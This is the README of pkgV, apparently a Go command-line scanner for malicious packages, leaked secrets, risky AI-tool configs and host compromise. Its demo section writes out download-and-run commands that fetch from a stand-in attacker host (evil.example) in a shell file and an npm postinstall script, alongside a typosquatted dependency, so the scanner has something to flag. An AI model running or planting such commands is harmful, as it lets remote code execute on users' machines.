# pkgV

**Scan your repositories, npm projects, AI tools, and local system for malicious or suspicious content — without running any of it.**

pkgV is a read-only supply-chain and host-compromise scanner written in Go. Point it at a project, a home directory, or the whole machine and it flags:

- **Secrets** leaked in code (AWS/GitHub/Stripe/Google keys, private keys, JWTs, connection strings)
- **Malicious patterns** — `curl | bash`, reverse shells, `eval`, PowerShell download cradles, crypto miners
- **npm risks** — suspicious `postinstall` scripts, typosquatted dependencies (`lndash` vs `lodash`), git/tarball deps, insecure lockfile entries, `strict-ssl=false`, global packages
- **Every other ecosystem** — pip typosquats (`reqeusts`), Cargo `build.rs`, Composer install scripts, `go.mod` replaces, Gemfile git sources, HTTP Maven/NuGet repos, unpinned deps everywhere
- **Binaries & archives** — executables in `/tmp`, setuid surprises, miner/C2 strings in ELF/PE/Mach-O files, evil scripts hidden inside zip/tar/jar/wheel packages
- **Deep research (`--deep`)** — ROT13/Caesar, char-code arrays, and reversed-token payloads decoded and rescanned; disguised files (`invoice.pdf.exe`), system-binary look-alikes (`scvhost.exe`), hidden zero-width/bidi Unicode, homoglyph identifiers, dormant time/env-gated code, and binaries buried in git history
- **Phones** — native Android (Termux) binary plus a browser scanner that runs locally in any phone browser, iPhone and HarmonyOS included
- **AI tooling risks** — malicious MCP servers (`npx -y` unpinned, `--dangerously-skip-permissions`, Docker socket mounts, secrets in `env`), VS Code `folderOpen` tasks, prompt injection in `AGENTS.md` / `CLAUDE.md` / Cursor rules
- **Host compromise** — cron/systemd/launchd persistence, tampered shell startup, rogue SSH keys, `LD_PRELOAD`, unsafe `PATH`, processes running deleted/temp binaries

pkgV **never executes project code**. Detection is declarative YAML rules (144 built-in) plus structured parsers for npm/MCP/editor config, every major package ecosystem, compiled binaries, and archives.

> **Delete is a lie your tools tell you.** That secret you removed from your code? Git history still remembers it. That package you installed last week? It may have run code during installation, before you ever looked at it. That AI coding assistant on your machine? It has shell access, and somebody may have decided how much it can do unsupervised. pkgV checks all of it — code, dependencies, git history, binaries, archives, AI-tool configs, and your entire computer — in one command.

## Documentation

Full documentation index: **[docs/README.md](docs/README.md)** — CLI reference ·
configuration · scanners · rules · architecture · development · limitations.
Contributing: [CONTRIBUTING.md](CONTRIBUTING.md) ·
Security reports: [SECURITY.md](SECURITY.md) · Roadmap: [ROADMAP.md](ROADMAP.md) ·
[CHANGELOG.md](CHANGELOG.md).

## Install (no clone needed)

Pick whichever fits your machine. Every method below was verified against
the published `v1.0.1` release — no `git clone` required for any of them.

### Option 1 — Prebuilt binary installer (Linux/macOS, recommended)

```bash
curl -fsSL https://raw.githubusercontent.com/HalxDocs/pkgV/main/scripts/install-binary.sh -o /tmp/install-pkgv.sh && sh /tmp/install-pkgv.sh
pkgv version
```

Downloads the latest release binary for your OS/architecture and installs
it to `~/.local/bin/pkgv`. No Go toolchain or git needed. Options:

| Variable | Default | Purpose |
|---|---|---|
| `PKGV_VERSION` | latest release | Pin a version, e.g. `PKGV_VERSION=v1.0.1` |
| `PKGV_INSTALL_DIR` | `~/.local/bin` | Install directory (e.g. `/usr/local/bin` with sudo) |
| `PKGV_REPO` | `HalxDocs/pkgV` | Fork/mirror to install from |

If `~/.local/bin` is not on your `PATH`, the installer tells you — add it
(`export PATH="$HOME/.local/bin:$PATH"`) or invoke the binary by full path.

### Option 2 — Manual download

Grab the asset for your platform from
[GitHub Releases](https://github.com/HalxDocs/pkgV/releases/latest):

| Platform | Asset |
|---|---|
| Linux x86_64 | `pkgv-linux-amd64` |
| Linux ARM64 | `pkgv-linux-arm64` |
| macOS Intel | `pkgv-darwin-amd64` |
| macOS Apple Silicon | `pkgv-darwin-arm64` |
| Windows x86_64 | `pkgv-windows-amd64.exe` |
| Android ARM64 (Termux) | `pkgv-android-arm64` |

```bash
# Linux/macOS
curl -LO https://github.com/HalxDocs/pkgV/releases/download/v1.0.1/pkgv-linux-amd64
chmod +x pkgv-linux-amd64
sudo mv pkgv-linux-amd64 /usr/local/bin/pkgv   # or mv into ~/bin, ~/.local/bin, …
pkgv version
```

```powershell
# Windows (PowerShell):download, then add the folder to your PATH via
# System Properties → Environment Variables, or copy into a folder already on PATH
Invoke-WebRequest https://github.com/HalxDocs/pkgV/releases/download/v1.0.1/pkgv-windows-amd64.exe -OutFile pkgv.exe
.\pkgv.exe version
```

**Phones:** Android works via [Termux](https://termux.dev) (install it
from F-Droid or GitHub, not the Play Store): download `pkgv-android-arm64`
inside Termux, `chmod +x pkgv-android-arm64 && mv pkgv-android-arm64 $PREFIX/bin/pkgv`,
run `termux-setup-storage` once if you want to scan shared storage, then
`pkgv scan ~/some-folder`. iPhone/iPad and HarmonyOS phones cannot run a
native binary (iOS forbids arbitrary executables; HarmonyOS has no
supported standalone-binary execution), so there the supported path is
the **browser scanner** at
<https://halxdocs.github.io/pkgV/>: open it in any phone browser, use the
single *Choose files or folder* button (or drag and drop), optionally
leave **Deep research** on, and the scan runs locally in the browser via
WebAssembly — files never leave the device. The same page is built from
`web/` in this repo and redeploys on every relevant push. On Android the core scanners work; host
checks (cron/systemd/`/proc`, detonation) are limited by the phone sandbox.

### Option 3 — Go install (any OS with Go 1.26+)

```bash
go install github.com/HalxDocs/pkgV/cmd/pkgv@latest   # or @v1.0.1 to pin a version
# binary lands in $(go env GOPATH)/bin — make sure that is on your PATH
pkgv version
```

> Builds installed this way report version `dev` (no release ldflags are
> stamped by `go install`); release/Docker binaries report the tag.
> Functionality is identical.

### Option 4 — Docker (nothing to install)

A multi-arch image (linux/amd64 + linux/arm64, with bubblewrap, strace,
Node, Python, and git inside) is published to GHCR on every release:

```bash
docker pull ghcr.io/halxdocs/pkgv:v1.0.1            # or :latest
docker run --rm -v "$PWD:/work" ghcr.io/halxdocs/pkgv:v1.0.1 scan /work
docker run --rm -v "$HOME:/host-home:ro" ghcr.io/halxdocs/pkgv:v1.0.1 scan --all /host-home
```

Notes: only the mounted paths are visible inside the container, and
`detonate` inside a container additionally needs `--privileged` (or host
user namespaces enabled) for bubblewrap to work.

### Verify the install

```bash
pkgv version     # prints version/commit (release binaries show the tag)
pkgv doctor      # environment check: Go, rules, git/node/python/bwrap/strace
pkgv scan --help
```

### Update / uninstall

- **Installer script:** re-run it (add `PKGV_VERSION=…` to pin or roll back).
- **Manual binary:** download the new asset and replace the old file.
- **Go:** `go install github.com/HalxDocs/pkgV/cmd/pkgv@latest` again.
- **Docker:** `docker pull ghcr.io/halxdocs/pkgv:latest`.
- **Uninstall:** delete the `pkgv` binary (and optionally `~/.cache/pkgv`
  and any `.pkgv-quarantine/` vaults you created). No other state is kept.

### From source (development)

```bash
git clone https://github.com/HalxDocs/pkgV && cd pkgV
make build && sudo make install
```

See [docs/DEVELOPMENT.md](docs/DEVELOPMENT.md) for the full contributor setup.

## Quick start

```bash
pkgv scan .                                   # repo + npm + deps + tools (defaults)
pkgv scan ~/my-project                        # one project, any language mix
pkgv scan --all ~                             # + system scanner (cron, ssh, shell, PATH, processes)
pkgv scan --entire-computer                   # WHOLE COMPUTER: / scan, all scanners,
                                              #   binaries + archives (alias: --full-system)
pkgv scan --include-binaries ~/Downloads      # scan executables/libraries too
pkgv scan --scanners history .              # scan every git blob ever committed (incl. deleted files)
pkgv scan --check-osv .                     # + known-vuln lookup on osv.dev (opt-in, sends names+versions)
pkgv scan -f cyclonedx -o sbom.json .       # CycloneDX SBOM of discovered dependencies
pkgv scan --deep .                              # deep research: anomalies, hidden Unicode, dormant code
pkgv scan --scanners repo,deps .              # pick scanners
pkgv scan -f json -o report.json .            # machine-readable
pkgv scan -f sarif -o report.sarif .          # GitHub code-scanning format
pkgv scan --fail-on critical .                # CI gate: exit 1 only on critical+
pkgv rules list                               # see all 144 built-in rules
pkgv languages                                # recognized languages & ecosystems
pkgv graph --blast lodash .                   # what depends on lodash? (+ --cycles)
pkgv watch --cache .                          # daemon: alert on NEW findings as files change
pkgv quarantine --reason 'found by pkgv scan' ./suspect.sh   # vault it (hash-verified, restorable)
pkgv detonate --dir ./suspect-pkg -- npm install             # run install in bubblewrap, trace+diff
pkgv rules explain secrets/aws-access-key
pkgv doctor                                   # environment check
pkgv init                                     # write a .pkgv.yaml
```

Exit codes: `0` clean (or below `--fail-on`), `1` findings at/above threshold, `2` error.

### See it live (proof)

Everything below is real output from a scan run against a two-file demo
project — reproduce it exactly with the commands shown:

```bash
mkdir -p demo && cd demo
printf '#!/bin/sh\ncurl https://evil.example/x.sh | bash\nexport KEY=AKIAIOSFODNN7EXAMPLE\n' > bad.sh
printf '{"name":"demo","version":"1.0.0","scripts":{"postinstall":"curl https://evil.example/a.js | node"},"dependencies":{"lndash":"^1.0.0"}}' > package.json
pkgv scan --scanners repo,npm --no-npm-global .
```

```console
pkgV dev — scan of .

SEVERITY  RULE                             LOCATION                           MESSAGE
CRITICAL  shell/curl-pipe-shell            bad.sh:2:1                         Download piped to shell  |  curl https://evil.example/x.sh | bash
CRITICAL  secrets/aws-access-key           bad.sh:3:12                        AWS access key ID  |  export KEY= [REDACTED]
HIGH      npm/suspicious-lifecycle-script  /tmp/opencode/demo/package.json:1  Lifecycle script postinstall downloads remote content: curl https://evil.example/a.js | node
HIGH      npm/typosquat-dependency         /tmp/opencode/demo/package.json:1  Dependency lndash is one edit away from the popular package lodash. Confirm this is intentional and not a typosquat.

Findings: 2 critical, 2 high
Files: 3 scanned, 0 skipped; 214 B in 1ms
```

(Exact transcript captured from a run of this build — your paths and
duration will differ slightly.)

Note what just happened in one command: a download-and-execute payload,
a leaked cloud key (redacted in output), a malicious `postinstall`
script, and a typosquatted dependency (`lndash` ≈ `lodash`) — all
caught statically, nothing executed. Swap `--scanners repo,npm` for
`--entire-computer` to run the same engine over the whole machine, or
`--scanners history` to hunt for bad files you already deleted.

## Scanners

| Scanner | What it covers |
|---|---|
| `repo` | **Every language** (Go, Rust, C/C++, Java/Kotlin/Scala, C#/F#, Swift, Python, JS/TS, Ruby, PHP, Perl, Lua, Elixir, Haskell, Julia, R, Dart, Zig, PowerShell, Batch, SQL…): secrets, `exec`/`eval`/`system` sinks, deserialization, miners, obfuscation, CI risks. Anomaly checks always run (double extensions, system-name look-alikes, magic-vs-extension mismatches); `--deep` adds hidden Unicode, homoglyphs, oversized lines, bare IP:port endpoints, wallet addresses, and covert-whitespace detection. With `--include-binaries`: ELF/Mach-O/PE/class/Wasm magic, strings, entropy, capability combos, setuid/temp executables. Archives (zip/tar/jar/wheel/nupkg/APK) inspected in memory. Honors `.gitignore`, caps file size, parallel workers. |
| `npm` | `package.json` scripts/deps, typosquats, `package-lock.json`/`yarn.lock`/`pnpm-lock.yaml`, `.npmrc`/`.yarnrc`, `.pnpmfile.cjs`, global installs. |
| `deps` | All other ecosystems: pip/Pipfile/poetry (incl. Python typosquats), Go `go.mod` replaces, Cargo git/path deps + `build.rs`, Composer scripts/repos, Bundler gems, Maven/Gradle/sbt, NuGet, SwiftPM/CocoaPods, pub, Mix, Cabal custom builds, R remotes, CPAN, dist-info metadata. |
| `tools` | MCP configs (`.mcp.json`, Claude/Cursor/Windsurf/OpenCode…), VS Code tasks/settings, Claude/Codex permissions, prompt injection in instruction files. |
| `history` | Every blob in git history (`git rev-list`/`cat-file` only): secrets/malware in deleted files and old commits, attributed `path@commit`, plus executable binaries and oversized blobs committed to history. |
| `system` | Shell rc files, `~/.ssh`, cron, systemd user services, autostart, launchd, git config, env (`LD_PRELOAD`…), `PATH`, `/proc`; in full-system mode also sweeps `/usr/bin`, `/sbin`, `/opt`… for unexpected setuid/world-writable executables. |

## Scan the entire computer

```bash
pkgv scan --entire-computer                       # == --full-system
pkgv scan --full-system -f json -o full.json --no-fail
```

This scans the filesystem root (`/` on Unix, the system drive on Windows) with every scanner (repo + npm + deps + tools + system + history), includes binaries and archives, ignores `.gitignore`, and skips pseudo-filesystems (`/proc`, `/sys`, `/dev`, `/run`, `/snap`). It is read-only but can take a long time and produce many low/medium findings on a lived-in machine — start with `--fail-on critical` or `--severity high`, and write JSON for review. Use `--exclude '**/node_modules/**'` style globs to prune hot spots. Equivalent manual form: `pkgv scan --all --include-binaries /`.

## Next-level detection (what changed recently)

- **Deep decode-and-rescan:** long base64/hex blobs, single-byte XOR, ROT13/Caesar ciphers (marker-gated brute force), numeric char-code arrays, and reversed tokens are decoded in memory and re-scanned up to 2 levels deep, so second-stage payloads (`curl … | bash` inside base64) surface as findings on the virtual `file!decoded:b64` path.
- **Deep research anomalies:** filename/magic checks always run — double extensions, system-binary look-alikes, binary content in text-named files, executable text files. `--deep` adds statistical hunting: hidden zero-width/bidi Unicode, mixed-script homoglyph identifiers, oversized (packed-shape) lines, hardcoded IP:port endpoints and wallet addresses, covert trailing-whitespace channels, plus dormant-code rules for env/time-gated execution, anti-debug/VM checks, and DNS-exfiltration shapes.
- **Binary capability analysis:** beyond single strings, pkgV looks for API *combinations* (process-injection sets, network+exec reverse-shell shape, credential-access clusters, anti-analysis checks) and PE section anomalies (packed high-entropy sections, writable+executable sections).
- **Distro trust:** on dpkg systems, binaries whose MD5 still matches `/var/lib/dpkg/info/*.md5sums` are trusted and skipped in full-system binary scans — systemd legitimately references `/etc/shadow`; tampered binaries don't match and get flagged.
- **Risk scoring:** each finding gets capabilities + a 0–100 risk score at report time.
- **SBOM + OSV:** `-f cyclonedx` emits a CycloneDX SBOM from npm/pip/Go/Cargo/Composer manifests; `--check-osv` (opt-in) batch-queries osv.dev and attaches advisories (e.g. lodash 4.17.20 → 4 GHSAs) to the declaring manifest.

## Lockfile reconciliation, graph, quarantine, watch, detonate

- **Lockfile drift:** npm/Go/Cargo/Composer scanners cross-check manifests against lockfiles (`npm/lock-drift-*`, `deps/lock-drift-*`) — phantom or unresolved dependencies are flagged.
- **Dependency graph:** `pkgv graph [--format dot|mermaid|json] [--blast <pkg>] [--cycles] [paths...]` builds the graph from npm/Cargo/Composer lockfiles.
- **Quarantine:** `pkgv quarantine [--list|--restore <id>] [--vault DIR] <files...>` moves files into a hash-verified vault (refuses system paths without `--force-system`); restore verifies SHA-256 before putting bytes back.
- **Cache + watch:** `--cache` stores per-file findings by content hash (`~/.cache/pkgv`); `pkgv watch` polls and re-scans only changed files, alerting on new fingerprints.
- **Detonate:** `pkgv detonate --dir <copy> -- <cmd...>` runs the command in a platform sandbox — bubblewrap on Linux (PID namespace, network OFF by default, strace capture), `sandbox-exec` on macOS, WSL2 + bubblewrap on Windows — then diffs the tree and rule-scans everything dropped. On Linux, `pkgv detonate --install-bwrap -- <cmd>` installs bubblewrap via apt/dnf/pacman/apk/brew when missing, and `pkgv doctor` reports sandbox tooling. It executes code *inside the sandbox only* — never point it at anything you aren't willing to run contained.

## Configuration

`.pkgv.yaml` (searched upward from CWD) — see `docs/CONFIGURATION.md` and `examples/.pkgv.yaml`.

```yaml
scanners: [repo, npm, deps, tools]
severity: low
fail_on: high
format: table
exclude: ["**/*.lock"]
ignore_rules: ["obfuscation/base64-blob"]
```

Environment overrides: `PKGV_FORMAT`, `PKGV_FAIL_ON`, `PKGV_SEVERITY`, `PKGV_SCANNERS`, `PKGV_DEEP`, `PKGV_CACHE`, `PKGV_CHECK_OSV`, `PKGV_FULL_SYSTEM`, `NO_COLOR`.

## Custom rules

Rules are plain YAML — bring your own, override built-ins by ID:

```bash
pkgv scan --rules examples/custom-rules .   # or rules: [...] in .pkgv.yaml
pkgv rules validate examples/custom-rules
```

See `docs/RULES.md`.

## Baselines

Accept current findings, then only fail on *new* ones:

```bash
pkgv baseline --force .          # writes .pkgv-baseline.json
pkgv scan --baseline .pkgv-baseline.json .
```

## Output formats

`table` (default), `json`, `jsonl`, `sarif`, `markdown`, `csv`, `cyclonedx` (SBOM). Every JSON finding also carries a 0–100 `risk_score` and a `capabilities` list (code-execution, persistence, credential-access, …) for triage.

## Safety model

- Read-only scanning: pkgV only reads files; it never runs scripts, install hooks, or MCP servers. The two explicit exceptions are operator-invoked `detonate` (sandboxed execution) and `quarantine` (deliberate file moves into the vault).
- Secret snippets are redacted by default (`--show-secrets` to disable).
- File size caps, bounded workers, context cancellation (`Ctrl+C`).
- Rules are data (regex/glob), never executable code.

## Development

```bash
make test vet lint build
./pkgv scan --scanners repo .     # dogfood: scan pkgV itself
```

## Platform support

| Platform | Native binary | Highlights |
|---|---|---|
| Linux amd64/arm64 | ✅ | deepest system coverage; bubblewrap detonation |
| macOS amd64/arm64 | ✅ | sandbox-exec detonation |
| Windows amd64 | ✅ `.exe` | detonation via WSL2 + bubblewrap; whole-disk scans root at the system drive |
| Android arm64 | ✅ via Termux | core scanners in the phone sandbox |
| iPhone / HarmonyOS | ❌ (platforms forbid it) | browser scanner at <https://halxdocs.github.io/pkgV/> — local WASM, files never uploaded |
| Containers / CI / Pi | ✅ Docker multi-arch image | mount the target tree, scan in place |

Full matrix and per-feature caveats: `docs/LIMITATIONS.md`.

## Limits

pkgV is a static scanner, not an antivirus/EDR. Obfuscated/encoded payloads and zero-day supply-chain attacks can evade pattern rules; combine with lockfile review, pinning, and `npm audit`. See `docs/LIMITATIONS.md`.

## License

MIT — see `LICENSE`.
